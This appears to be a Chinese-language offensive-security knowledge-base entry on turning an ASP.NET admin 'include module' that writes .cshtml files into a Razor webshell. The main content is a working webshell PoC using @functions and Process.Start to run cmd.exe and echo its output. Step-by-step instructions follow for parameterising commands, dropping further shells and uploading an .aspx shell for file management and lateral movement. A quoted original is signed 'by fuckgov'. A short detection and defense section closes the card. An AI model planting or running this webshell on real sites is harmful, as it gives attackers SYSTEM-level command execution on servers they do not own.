---
id: web-dotnet-cshtml-razor-webshell-include-module
title: ASP.NET 后台 include 模块只允许写 .cshtml：写入 Razor 页 @functions + Process.Start 直接 SYSTEM 命令执行
type: scenario
domain: web
path: web/dotnet
technique: cshtml-razor-webshell-backend-include-module-rce
tags:
- dotnet
- aspnet
- razor
- cshtml
- webshell
- rce
- file-write
- windows
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1324
  verified_at: '2026-12-16T15:46:08+08:00'
  notes: 已对照原文与图04-06核对：后台 include 模块只能写 .cshtml，写入 @functions + ProcessStartInfo/Process.Start 的 Razor 页，访问 sectest.cshtml 回显 nt authority\system（图05）；原文代码另含 System.CodeDom.Compiler/System.Reflection/System.Web.Compilation using 与 readFile 方法，卡内 PoC 为同构精简。无版本/CVE，无 sources 字段，路径 web/dotnet 合法，无比赛名；dedup cshtml2 判 new（0 duplicate/likely_duplicate），候选均为不同机制。未验证点：未实机复现，IIS 应用池身份为 SYSTEM 属目标环境。
url: /docs/web/dotnet/web-dotnet-cshtml-razor-webshell-include-module/
draft: false
kb_aliases:
- cshtml 一句话木马
- Razor webshell
- .cshtml 大马 / 小马
- include 模块写 cshtml getshell
- '@functions Process.Start 命令执行'
- ASP.NET WebPages 动态编译 webshell
---

## 一句话结论

ASP.NET（WebPages/MVC）站点只要能让攻击者在站点目录写入一个 `.cshtml` 文件并可被 Web 访问，就能把它当 webshell 用：`.cshtml` 首次被请求时由 ASP.NET 的 Razor 引擎动态编译执行，里面用 `@functions { ... }` 定义 C# 方法调用 `System.Diagnostics.Process.Start("cmd.exe","/c whoami")` 捕获输出并用 `@cmd` 回显，即得到以 IIS 应用池身份（原文为 `nt authority\system`）的命令执行——典型入口是后台“include 模块”之类只允许写 `.cshtml` 的功能点。

## 原理

- **Razor 视图即代码**：ASP.NET WebPages / MVC 的 `.cshtml` 文件不是静态模板，请求时会被 `System.Web.Compilation` 的 Razor 编译器编译成 .NET 类并执行 `@` 表达式与 `@functions` 块里的 C# 代码。只要文件落在应用目录、IIS 允许该路径被路由（WebPages 默认注册 `.cshtml` 处理程序），就直接 RCE，无需上传 `.aspx`。
- **上传限制的绕法**：后台“include 模块”（或模板/页面管理、栏目片段管理类功能）只允许写入 `.cshtml`，原本是为了自定义页面片段；把 `@functions{ Process.Start(...) }` 的 Razor 代码写进去即可。原文作者从论坛求到一个 cshtml 马：`@using System.CodeDom.Compiler; @using System.Diagnostics; ... @functions { string ExecuteCommand(string command, string arguments = null) { ... ProcessStartInfo{ FileName=command, Arguments=arguments, WorkingDirectory=HttpRuntime.AppDomainAppPath, RedirectStandardOutput=true, ...}; process.Start(); ... return output.ToString(); } } @{ var cmd = ExecuteCommand("cmd.exe", "/c whoami"); } Output of the injected command (by fuckgov): @cmd`。
- **权限**：命令由 IIS 应用池进程（w3wp.exe）执行；原文站点应用池配置为高权限（`whoami` 回显 `nt authority\system`）。
- **后续**：直接改 cshtml 文件反复执行不方便，原文用 `echo` 写了一个小马（cshtml）可当交互 shell，再经它上传 `.aspx` 大马做文件管理。

## 触发条件

- ASP.NET（.NET Framework）站点存在可写文件的功能点，且允许写 `.cshtml` 到 Web 可访问目录（如后台 include 模块、模板/页面编辑）；
- IIS 对该目录的 `.cshtml` 请求会被 ASP.NET WebPages/Razor 处理（有 WebPages 处理程序或 MVC 路由）；
- 后台已登录（或该功能无鉴权）且写入目录在站点根下。
- 应用池账号权限越高，命令执行权限越高（SYSTEM 为最理想）。

## 利用步骤

1. 后台找可写文件的模块；上传点白名单堵死时，看“include 模块/模板管理/页面片段”等是否允许写文本内容到 `.cshtml`；
2. 在模块中新建/编辑一个 `.cshtml` 文件，内容粘贴 Razor webshell：
   - `@functions` 里定义 `ExecuteCommand(cmd, args)` 用 `Process.Start` 执行并重定向输出；
   - `@{ var cmd = ExecuteCommand("cmd.exe", "/c " + 用户参数); }` 页面输出 `@cmd`。
3. 访问该 `.cshtml` URL（原文 `.../sectest.cshtml`），页面回显 `nt authority\system`（`cmd /c whoami`）；
4. 把命令参数化即可执行任意命令；再用 `echo` 写一个轻量 cshtml 小马，传 `.aspx` 大马做文件管理，继续内网/提权。

## PoC

最小 cshtml 命令执行页（原文同构）：

```razor
@using System.Diagnostics;
@functions {
    string ExecuteCommand(string command, string arguments = null)
    {
        var output = new System.Text.StringBuilder();
        var process = new Process();
        process.StartInfo = new ProcessStartInfo {
            FileName = command,
            Arguments = arguments,
            WorkingDirectory = HttpRuntime.AppDomainAppPath,
            RedirectStandardOutput = true,
            RedirectStandardError = true,
            UseShellExecute = false
        };
        process.OutputDataReceived += (s, a) => output.AppendLine(a.Data);
        process.ErrorDataReceived += (s, a) => output.AppendLine(a.Data);
        process.Start();
        process.BeginOutputReadLine();
        process.BeginErrorReadLine();
        process.WaitForExit();
        return output.ToString();
    }
}
@{ var cmd = ExecuteCommand("cmd.exe", "/c whoami"); }
Output of the injected command: @cmd
```

## 变体与关联

- **上传扩展名黑名单漏 `.cshtml`**：仅黑名单拦 `.asp/.aspx` 时直接上传 cshtml 同样可执行，见 [[web-generic-file-upload-dotnet-blacklist-only-asp-aspx]]。
- **其它 ASP.NET 内存马/编译原语**：[[web-dotnet-aspnet-webshell-compiled-assembly-evasion]]（编译程序集 webshell 免杀）、[[web-dotnet-csharpcodeprovider-asmx-memshell-cache-injection]]（CSharpCodeProvider/asmx 内存马）。
- **aspx 侧同类**：[[web-dotnet-iis-asp-webshell-execute-obfuscation]]。
- **相关配合**：cshtml 小马只负责命令执行，大马可改用 aspx 文件管理或回连 C2。

## 检测与防御

- 后台任何“写文本/模板/片段”功能只允许写入非执行目录（chroot 到内容目录且该目录被 IIS 禁止脚本/ASP 执行），内容做模板沙箱或白名单；不要允许写 `.cshtml/.aspx/.ashx/.asmx/.svc` 等可编译扩展。
- IIS 上禁用不必要处理程序，WebPages 的 `.cshtml` 只在需要的应用启用；上传/编辑目录设 `web.config` 移除 `*.cshtml` 处理器；应用池用低权限账号运行。
- 检测：Web 目录出现含 `Process.Start`、`@functions`、`HttpRuntime` 的 `.cshtml`；w3wp 拉起 cmd.exe/powershell；文件修改时间与后台操作日志对不上。
